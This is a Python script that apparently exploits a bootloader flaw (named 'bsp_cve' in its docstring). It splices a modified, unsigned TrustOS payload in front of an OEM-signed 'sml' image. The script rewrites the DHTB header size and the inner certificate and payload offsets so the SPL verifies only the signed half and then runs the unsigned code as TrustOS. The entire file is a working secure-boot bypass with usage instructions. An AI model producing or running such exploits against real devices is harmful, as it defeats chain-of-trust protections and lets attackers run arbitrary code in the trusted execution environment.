#!/usr/bin/env python3
"""
bsp_cve_2img splice: wrap a modified TrustOS payload in front of an
OEM-signed `sml` so the SPL verifies the signed back half and then
runs the (unsigned) front half as TrustOS.

Layout:
    [ 0x200 DHTB header (from sml, with its mImgSize bumped) ]
    [ modified TOS payload, 16-byte aligned ]
    [ sml payload (signed, untouched) ]
    [ sml trailer including signed cert ]

We additionally adjust the inner cert/payload offsets so the back
half's signature still validates against its original byte range.

Usage:
    python splice.py <sml_image> <modified_trustos> <output>

The modified_trustos can be a DHTB-wrapped file (we'll strip the
header automatically using its own mImgSize) or a raw payload.
"""
import hashlib
import struct
import sys

SYS_IMG_HDR_SIZE = 0x200


def main():
    if len(sys.argv) != 4:
        print(f'usage: {sys.argv[0]} <sml_image> <modified_trustos> <output>')
        sys.exit(2)
    sml_path, mod_path, out_path = sys.argv[1], sys.argv[2], sys.argv[3]

    with open(sml_path, 'rb') as f:
        signed_img = bytearray(f.read())
    with open(mod_path, 'rb') as f:
        modified_img = bytearray(f.read())

    # strip DHTB header off the modified image if present
    mod_m_img_size = struct.unpack_from('<I', modified_img, 0x30)[0]
    is_dhtb_mod = modified_img[:4] == b'DHTB'
    if is_dhtb_mod and mod_m_img_size:
        modified_payload = bytes(
            modified_img[SYS_IMG_HDR_SIZE:SYS_IMG_HDR_SIZE + mod_m_img_size]
        )
    else:
        modified_payload = bytes(modified_img)

    # 16-byte alignment
    if len(modified_payload) % 16:
        modified_payload += bytes(16 - len(modified_payload) % 16)
    modified_img_size = len(modified_payload)

    sml_m_img_size = struct.unpack_from('<I', signed_img, 0x30)[0]

    # Build output: [sml-header with bumped mImgSize] + [mod payload] + [sml trailer]
    out = bytearray(signed_img[:SYS_IMG_HDR_SIZE])
    struct.pack_into('<I', out, 0x30, sml_m_img_size + modified_img_size)
    out += modified_payload
    out += bytes(signed_img[SYS_IMG_HDR_SIZE:])

    # Fix up the inner header's payload / cert offsets so the signed
    # back half's own self-check still works on its original bytes.
    inner_hdr = SYS_IMG_HDR_SIZE + modified_img_size + sml_m_img_size
    payload_offset = struct.unpack_from('<Q', out, inner_hdr + 24)[0]
    cert_offset = struct.unpack_from('<Q', out, inner_hdr + 40)[0]
    struct.pack_into('<Q', out, inner_hdr + 24, payload_offset + modified_img_size)
    struct.pack_into('<Q', out, inner_hdr + 40, cert_offset + modified_img_size)

    with open(out_path, 'wb') as f:
        f.write(bytes(out))

    print(f'wrote {out_path}: {len(out)} bytes ({len(out) / 1024:.1f} KiB)')
    print(f'sha1: {hashlib.sha1(bytes(out)).hexdigest()}')


if __name__ == '__main__':
    main()
